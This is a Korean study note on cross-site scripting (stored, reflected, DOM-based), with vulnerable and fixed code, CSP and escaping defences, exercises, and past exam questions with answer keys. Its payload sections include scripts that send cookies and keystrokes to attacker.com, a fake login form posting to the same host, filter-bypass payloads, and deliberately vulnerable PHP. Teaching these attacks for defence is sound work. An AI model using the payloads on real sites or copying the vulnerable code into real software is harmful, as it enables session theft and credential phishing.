# 03. XSS(Cross-Site Scripting) 공격 유형

## 📋 개요

XSS는 웹 애플리케이션에 악성 스크립트를 삽입하여 사용자의 브라우저에서 실행시키는 공격입니다. Stored, Reflected, DOM-based 세 가지 유형이 있으며, CSP와 입력/출력 검증으로 방어합니다.

## 📚 상세 내용

### 1. XSS 유형 비교

```mermaid
graph TB
    XSS[XSS 공격 유형]
    
    XSS --> Stored[Stored XSS<br/>저장형<br/>가장 위험]
    XSS --> Reflected[Reflected XSS<br/>반사형<br/>일회성]
    XSS --> DOM[DOM-based XSS<br/>DOM 조작<br/>클라이언트측]
    
    Stored --> S1[DB에 저장<br/>모든 사용자 영향]
    Reflected --> R1[URL 파라미터<br/>특정 사용자만]
    DOM --> D1[JavaScript로 처리<br/>서버 무관]
    
    style Stored fill:#ffcdd2
    style Reflected fill:#f8bbd0
    style DOM fill:#e1bee7
```

### 2. Stored XSS (저장형)

**공격 시나리오**:
```mermaid
sequenceDiagram
    participant A as 공격자
    participant S as 서버
    participant V as 피해자
    
    A->>S: 악성 스크립트 포함 게시글 작성<br/><script>alert(document.cookie)</script>
    S->>S: DB에 저장
    
    V->>S: 게시글 조회 요청
    S->>V: 악성 스크립트 포함 페이지 전송
    V->>V: 스크립트 실행<br/>쿠키 탈취
    
    Note over A,V: 모든 방문자가 피해
```

**취약한 코드**:
```php
<?php
// 게시글 저장 (취약)
$comment = $_POST['comment'];
mysqli_query($conn, "INSERT INTO comments (text) VALUES ('$comment')");

// 게시글 출력 (취약)
$result = mysqli_query($conn, "SELECT * FROM comments");
while($row = mysqli_fetch_array($result)) {
    echo $row['text'];  // XSS 취약!
}
?>
```

**공격 페이로드**:
```html
<!-- 쿠키 탈취 -->
<script>
document.location='http://attacker.com/steal.php?cookie='+document.cookie;
</script>

<!-- 키로거 -->
<script>
document.onkeypress = function(e) {
    fetch('http://attacker.com/log?key=' + e.key);
}
</script>

<!-- 가짜 로그인 폼 -->
<div style="position:absolute;top:0;left:0;width:100%;height:100%;background:white;">
<form action="http://attacker.com/phish.php">
    Username: <input name="user"><br>
    Password: <input type="password" name="pass"><br>
    <input type="submit">
</form>
</div>
```

### 3. Reflected XSS (반사형)

**공격 URL**:
```
http://example.com/search?q=<script>alert(document.cookie)</script>

http://example.com/error?msg=<img src=x onerror=alert(1)>

http://example.com/page?name=<svg onload=alert(1)>
```

**취약한 코드**:
```php
<?php
// 검색 결과 출력 (취약)
$query = $_GET['q'];
echo "검색 결과: " . $query;  // XSS 취약!
?>
```

**안전한 코드**:
```php
<?php
// 출력 인코딩
$query = $_GET['q'];
echo "검색 결과: " . htmlspecialchars($query, ENT_QUOTES, 'UTF-8');
?>
```

### 4. DOM-based XSS

**취약한 JavaScript**:
```html
<script>
// URL에서 파라미터 읽기
var name = location.search.split('name=')[1];
document.getElementById('welcome').innerHTML = 'Welcome ' + name;  // XSS 취약!
</script>

<!-- 공격 URL -->
<!-- http://example.com/?name=<img src=x onerror=alert(1)> -->
```

**안전한 코드**:
```html
<script>
// textContent 사용 (HTML 해석 안 함)
var name = location.search.split('name=')[1];
document.getElementById('welcome').textContent = 'Welcome ' + decodeURIComponent(name);

// 또는 DOMPurify 사용
var clean = DOMPurify.sanitize(name);
document.getElementById('welcome').innerHTML = 'Welcome ' + clean;
</script>
```

### 5. XSS 방어 기법

**입력 검증**:
```python
import re
from html import escape

def sanitize_input(user_input):
    # HTML 태그 제거
    clean = re.sub(r'<[^>]*>', '', user_input)
    
    # 특수 문자 이스케이프
    clean = escape(clean)
    
    # 길이 제한
    if len(clean) > 1000:
        clean = clean[:1000]
    
    return clean
```

**출력 인코딩**:
```javascript
// JavaScript
function escapeHtml(unsafe) {
    return unsafe
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
}

// 사용
document.getElementById('output').textContent = userInput;  // 안전
// document.getElementById('output').innerHTML = userInput;  // 위험
```

**Content Security Policy (CSP)**:
```html
<!-- HTML 헤더 -->
<meta http-equiv="Content-Security-Policy" 
      content="default-src 'self'; script-src 'self' https://trusted.cdn.com; style-src 'self' 'unsafe-inline';">
```

```apache
# Apache 설정
Header set Content-Security-Policy "default-src 'self'; script-src 'self' https://trusted.cdn.com; object-src 'none';"
```

```nginx
# Nginx 설정
add_header Content-Security-Policy "default-src 'self'; script-src 'self' https://trusted.cdn.com; img-src 'self' data: https:;";
```

**CSP 정책 예시**:
```
default-src 'self'                    # 기본: 같은 도메인만
script-src 'self' https://cdn.com     # 스크립트: 자신 + CDN
style-src 'self' 'unsafe-inline'      # 스타일: 자신 + 인라인
img-src * data:                       # 이미지: 모든 소스
connect-src 'self' https://api.com    # AJAX: 자신 + API
font-src 'self' https://fonts.com     # 폰트: 자신 + 폰트 서버
object-src 'none'                     # 플러그인: 차단
base-uri 'self'                       # base 태그: 자신만
form-action 'self'                    # form: 자신만
frame-ancestors 'none'                # iframe: 차단
```

### 6. XSS 우회 기법

**필터 우회**:
```html
<!-- 대소문자 변형 -->
<ScRiPt>alert(1)</sCrIpT>

<!-- 인코딩 -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">

<!-- 이벤트 핸들러 -->
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<svg onload=alert(1)>

<!-- JavaScript 프로토콜 -->
<a href="javascript:alert(1)">Click</a>

<!-- 공백 우회 -->
<img/src=x/onerror=alert(1)>

<!-- 주석 이용 -->
<script><!--
alert(1)
//--></script>
```

## 🔗 출처 및 참고자료

1. **OWASP**:
   - [XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
   - [DOM based XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)

2. **도구**:
   - [DOMPurify](https://github.com/cure53/DOMPurify)
   - [XSStrike](https://github.com/s0md3v/XSStrike)

## 💡 핵심 과제

### 과제 1: XSS 취약점 테스트
```html
<!-- 테스트 페이로드 -->
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
'><script>alert(1)</script>
javascript:alert(1)
```

### 과제 2: CSP 검증
```bash
# CSP 헤더 확인
curl -I https://example.com | grep Content-Security-Policy

# CSP 위반 보고서 수집
# CSP에 report-uri 추가
Content-Security-Policy: default-src 'self'; report-uri /csp-report
```

### 과제 3: XSS 필터 구현
```python
from html import escape
import re

def xss_filter(text):
    # HTML 엔티티 인코딩
    text = escape(text)
    
    # 위험한 태그 제거
    dangerous_tags = ['script', 'iframe', 'object', 'embed']
    for tag in dangerous_tags:
        text = re.sub(f'<{tag}[^>]*>.*?</{tag}>', '', text, flags=re.IGNORECASE)
    
    # 이벤트 핸들러 제거
    text = re.sub(r'on\w+\s*=', '', text, flags=re.IGNORECASE)
    
    # javascript: 프로토콜 제거
    text = re.sub(r'javascript:', '', text, flags=re.IGNORECASE)
    
    return text
```

## 📝 주요 기출문제

### 문제 1 (2023년 기출)
**문제**: XSS 공격 유형 중 가장 위험한 것은?

1. Reflected XSS
2. Stored XSS
3. DOM-based XSS
4. Self XSS

**정답**: 2번

**해설**: Stored XSS는 악성 스크립트가 서버에 저장되어 모든 사용자에게 영향을 미치므로 가장 위험합니다.

---

### 문제 2 (2024년 기출)
**문제**: XSS 방어를 위한 Content Security Policy(CSP)의 역할은?

1. SQL Injection 방어
2. 허용된 스크립트 소스만 실행
3. 암호화 강화
4. 세션 관리

**정답**: 2번

**해설**: CSP는 허용된 소스에서 로드된 스크립트만 실행하도록 제한하여 XSS를 방어합니다.

---

### 문제 3 (2022년 기출)
**문제**: 다음 중 XSS 방어 기법이 아닌 것은?

1. 입력 검증
2. 출력 인코딩
3. Prepared Statement
4. CSP 설정

**정답**: 3번

**해설**: Prepared Statement는 SQL Injection 방어 기법이며, XSS와는 관련이 없습니다.

---

### 문제 4 (2024년 기출)
**문제**: DOM-based XSS의 특징은?

1. 서버에 저장됨
2. URL 파라미터 이용
3. 클라이언트 측 JavaScript로 처리
4. 데이터베이스 조작

**정답**: 3번

**해설**: DOM-based XSS는 서버를 거치지 않고 클라이언트 측 JavaScript에서 DOM을 조작하여 발생합니다.

---

### 문제 5 (2023년 기출)
**문제**: HTML 출력 시 XSS를 방어하기 위한 함수는?

1. htmlspecialchars()
2. mysql_real_escape_string()
3. base64_encode()
4. md5()

**정답**: 1번

**해설**: htmlspecialchars()는 HTML 특수 문자를 엔티티로 변환하여 XSS를 방어합니다.

---

## 🎯 학습 체크리스트

- [ ] XSS 3가지 유형 차이점 이해
- [ ] Stored vs Reflected vs DOM-based
- [ ] 입력 검증 및 출력 인코딩
- [ ] CSP 설정 방법
- [ ] DOMPurify 사용법
- [ ] XSS 우회 기법
- [ ] 안전한 JavaScript 코딩
